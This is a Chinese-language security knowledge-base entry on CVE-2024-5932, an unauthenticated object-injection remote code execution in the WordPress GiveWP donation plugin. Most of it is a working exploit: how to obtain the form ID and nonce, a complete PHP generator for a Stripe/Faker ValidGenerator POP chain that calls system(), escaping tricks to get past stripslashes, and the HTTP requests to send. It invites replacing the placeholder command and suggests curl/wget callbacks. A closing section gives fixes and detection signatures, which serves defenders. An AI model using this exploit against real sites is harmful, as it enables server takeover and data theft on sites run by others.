---
id: web-php-deserialization-wordpress-givewp-give-title-donor-meta-unserialize-pop-rce
title: WordPress GiveWP give_title 捐赠者头衔未授权对象注入：donor meta 的 maybe_unserialize 与 Stripe/ValidGenerator POP 链执行 shell_exec
type: scenario
domain: web
path: web/php/deserialization
technique: wordpress-givewp-give-title-donor-meta-maybe-unserialize-pop-rce
affected_versions: GiveWP <= 3.14.1
tags:
- php
- wordpress
- wordpress-plugin
- givewp
- deserialization
- object-injection
- pop-chain
- maybe-unserialize
- tostring
- call-user-func
- rce
cve:
- CVE-2024-5932
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1163
  verified_at: '2026-12-13T14:20:35+08:00'
  notes: 已对照原文全文与30张截图核对：nopriv nonce 获取、give_title 写 donor meta、maybe_unserialize、Stripe/Faker/Onboarding POP 链、maxRetries 与三次 stripslashes 细节均与原文一致，affected_versions 与原文版本范围一致
url: /docs/web/php/deserialization/web-php-deserialization-wordpress-givewp-give-title-donor-meta-unserialize-pop-rce/
draft: false
kb_aliases:
- GiveWP 反序列化
- GiveWP 对象注入
- give_title 注入
- GiveWP CVE-2024-5932
- donor meta 反序列化
- Give 捐赠表单 RCE
- GiveWP POP 链
---

## 一句话结论

WordPress GiveWP <= 3.14.1 的捐赠表单把未过滤的 `give_title`（捐赠者头衔）原样写入 donor meta，随后渲染捐赠通知邮件时 `get_meta(single=true)` 对它执行 `maybe_unserialize`，再由 `"{$title_prefix} {$name}"` 字符串插值触发 `__toString`，接上插件 vendor 自带的 Stripe/Faker/Onboarding 对象图即可在未授权状态下执行任意命令（CVE-2024-5932）。

## 原理

- **入口与 nonce“绕过”**：`give_process_donation_form()` 先 `give_clean($_POST)`，再 `give_verify_donation_form_nonce($post_data['give-form-hash'], $post_data['give-form-id'])`。`give-form-hash` 就是 `wp_create_nonce("give_donation_form_nonce_{$form_id}")`，而插件把两个 `wp_ajax_nopriv_` 动作暴露给未登录用户：`give_form_search` 返回 donation form 的 id，`give_donation_form_nonce` 按 `give_form_id` 现场生成 hash。nonce 是给“跨站伪造”用的，对能直接访问站点的远程未授权攻击者不构成障碍。
- **注入路径（写库时只是字符串）**：`give_title` 进入 `$user_info['title']`，随 `$donation_data['user_info']` 经 `give_send_to_gateway` → 网关适配器 `handleBeforeGateway` → `FormData::fromRequest` → `getOrCreateDonor(..., $formData->donorInfo->honorific, ...)`，最终作为 `_give_donor_title_prefix` 写入 donor meta 表。序列化串在这一步不会被解析。
- **反序列化 sink**：捐赠保存后触发邮件通知，`give_do_email_tags()` 逐个渲染 `{first_name}` 等标签，`give_email_tag_first_name()` 调 `give_get_payment_meta_user_info($payment_id)`，其中 `Give()->donor_meta->get_meta($donor_id, '_give_donor_title_prefix', true)` 的 single 分支执行 `maybe_unserialize($meta_cache[$meta_key][0])`，库里的字符串在这里变成对象。
- **__toString 触发**：`give_get_email_names($donor_info)` 发现 `title` 非空后调用 `give_get_donor_name_with_title_prefixes($user_info['title'], $user_info['last_name'])`，函数体里的 `"{$title_prefix} {$name}"` 让 PHP 对对象做字符串拼接，调用其 `__toString()`。
- **POP 链**：`Stripe\StripeObject::__toString()` → `toArray()` 遍历 `_values` 并对内部对象继续 `toArray()` → `Give\PaymentGateways\DataTransferObjects\GiveInsertPaymentData::toArray()` → `getLegacyBillingAddress()` 读取 `$this->userInfo['address']->address1` → 地址对象换成全局 `Give` 类时触发其 `__get('address1')`，把属性访问转发到 `$this->container->get('address1')` → container 为 `Give\Vendors\Faker\ValidGenerator`（无 `get()` 方法，转入 `__call('get', ['address1'])`）→ 第一轮 `call_user_func_array([$this->generator, 'get'], ['address1'])` 调用 `Give\Onboarding\SettingsRepository::get()` 返回 `$settings['address1']`（即待执行命令字符串），然后 `while (!call_user_func($this->validator, $res))` 以 `validator='system'` 对该字符串执行命令。
- **为什么必须赋 maxRetries**：`ValidGenerator::__call` 里 `++$i; if ($i > $this->maxRetries) throw new OverflowException;` 在 `call_user_func` 之前判断，`maxRetries` 为 0/null 时命令根本不会执行；PoC 赋 1（命令有输出则第一轮后正常退出，无输出则第二轮抛异常，但命令已执行）。
- **stripslashes_deep 三次剥斜杠**：入口 `give_clean()`、`$donation_data['user_info'] = stripslashes_deep($user_info)`、网关 hook 内的 `give_clean($legacyPaymentData)` 共三次 `stripslashes_deep`（`stripslashes_from_strings_only`）。序列化串里的命名空间反斜杠会被逐层剥掉，因此 payload 中每个 `\` 要写成 4 个（原文 exp 用 `str_replace('\\', '\\\\\\\\', $a)` 生成），否则类名被破坏、反序列化失败。

## 触发条件

- GiveWP <= 3.14.1（插件 vendor 自带 `stripe/stripe-php`、Faker、`Give\Onboarding\SettingsRepository` 等链上类）。
- 站点存在已发布的 donation form（可经 `give_form_search` 取到 id）；表单未要求额外人机校验。
- 捐赠通知邮件处于启用状态并会在本次捐赠流程中渲染 email tags（默认新捐赠通知即会）；即使本次未触发，注入值仍持久化在 donor meta，后续任何渲染该 tag 的流程（重发通知、导出）也会反序列化。
- `give_title` 无格式/类型校验，POST 可控。
- PHP 未禁用 `system` 等函数（`call_user_func` 的 validator 可换其他函数）。

## 利用步骤

1. 取 form id：POST `/wp-admin/admin-ajax.php`，body `action=give_form_search`（可带 `s=` 搜索词），响应如 `[{"id":9,"name":""}]`。
2. 取 hash：POST 同端点 `action=give_donation_form_nonce&give_form_id=9`，响应 `{"success":true,"data":"0b3eca1249"}`，即 `give-form-hash`。
3. 生成 payload：按原文脚本构造对象图并 `serialize()`，再把每个反斜杠替换成 4 个，抵消三次 `stripslashes_deep`。
4. 以未登录身份 POST 捐赠表单（`give-form-id`、`give-form-hash`、`give_title=<payload>`、金额/gateway/donor 等表单必填字段），请求经 `give_process_donation_form` 写 donor meta、完成捐赠、触发邮件 tag 渲染，`maybe_unserialize` → `__toString` → POP 链执行 `settings['address1']` 里的命令。
5. 将 `settings['address1']` 换成带外回调（curl/wget 请求可控主机）验证执行；测试后用正常数据覆盖 donor meta 清理。

## PoC

对象图生成（原文 exp，命令用 `calc` 占位，实际替换为要执行的命令）：

```php
<?php
namespace Stripe{
    class StripeObject {
        public $_values;
        public function __construct($o){ $this->_values["test"] = $o; }
    }
}
namespace Give\PaymentGateways\DataTransferObjects{
    final class GiveInsertPaymentData {
        public $userInfo;
        public function __construct($o){ $this->userInfo["address"] = $o; }
    }
}
namespace Give\Vendors\Faker{
    class ValidGenerator {
        public $validator;
        public $generator;
        public $maxRetries;
        public function __construct($o){
            $this->validator = 'system';   // 收尾执行的函数
            $this->generator = $o;         // SettingsRepository
            $this->maxRetries = 1;         // 必须赋值，否则进不了 call_user_func
        }
    }
}
namespace Give\Onboarding{
    class SettingsRepository {
        public $settings;
        public function __construct(){ $this->settings["address1"] = "calc"; } // 这里换成命令
    }
}
namespace {
    final class Give {
        public $container;
        public function __construct($o){ $this->container = $o; }
    }
    $a = new \Stripe\StripeObject(
        new \Give\PaymentGateways\DataTransferObjects\GiveInsertPaymentData(
            new \Give(
                new \Give\Vendors\Faker\ValidGenerator(
                    new \Give\Onboarding\SettingsRepository()
                )
            )
        )
    );
    $output = str_replace('\\', '\\\\\\\\', serialize($a)); // 抵消三次 stripslashes_deep
    echo $output;
}
```

请求流程（字段值按目标表单补齐）：

```http
POST /wp-admin/admin-ajax.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

action=give_form_search
```

```http
POST /wp-admin/admin-ajax.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

action=give_donation_form_nonce&give_form_id=9
```

```http
POST /donations/<form-slug>/ HTTP/1.1
Content-Type: application/x-www-form-urlencoded

give-form-id=9&give-form-hash=0b3eca1249&give_title=<上一步 payload>&give-amount=10&give-gateway=manual&...
```

## 变体与关联

- **同注入点换 sink**：把 donor meta 里的对象换成 TCPDF 对象可删除任意文件，见 `[[web-php-deserialization-tcpdf-destruct-destroy-imagekeys-unlink-file-delete]]`。
- **同类 ValidGenerator 收尾链**：Laravel 系 `[[web-php-deserialization-laravel832-importconfigurator-validgenerator-call-user-func-system]]`、Yii 系 `[[web-php-deserialization-yii2-context-testsuite-faker-validgenerator-system]]` 复用相同的 `call_user_func($validator, $res)` 收尾；本链区别在入口是 WordPress 插件 + donor meta 的 `maybe_unserialize`，`__toString` 由邮件 tag 字符串插值触发。
- **WordPress 插件反序列化对比**：`[[web-php-deserialization-wordpress-64-wp-html-token-phar-chain]]` 走 phar 触发，本链走数据库字段 maybe_unserialize。
- **通用防御绕过**：nonce 由公开 nopriv 动作签发的模式在 WordPress 插件里很常见，nonce 只能防 CSRF，不能当作未授权访问边界。

## 检测与防御

- **修复**：升级 GiveWP 至 3.14.2 及以上；对 donor meta 中来自用户输入的字段禁止 `maybe_unserialize`（改纯文本或 JSON 并校验）。
- **代码层**：`get_meta` 返回前使用 `unserialize($data, ['allowed_classes' => false])` 或 `maybe_unserialize` 的受控替代；对 `give_title` 做白名单/长度校验。
- **检测**：`admin-ajax.php` 中连续出现 `action=give_form_search` 与 `action=give_donation_form_nonce` 后紧跟带 `give_title` 的捐赠 POST；`give_title` 值含 `O:`/`C:`/`a:` 序列化特征或成片反斜杠（`\\\\`）；donor meta `_give_donor_title_prefix` 出现序列化类名（`Stripe\StripeObject`、`Give\Vendors\Faker\ValidGenerator` 等）；PHP error log 中 `maybe_unserialize`/`unserialize` 相关告警。
- **加固**：WAF 对 `give_title` 的序列化模式拦截；`disable_functions` 限制 `system`/`exec`；Web 进程最小权限，降低文件删除与命令执行影响面。
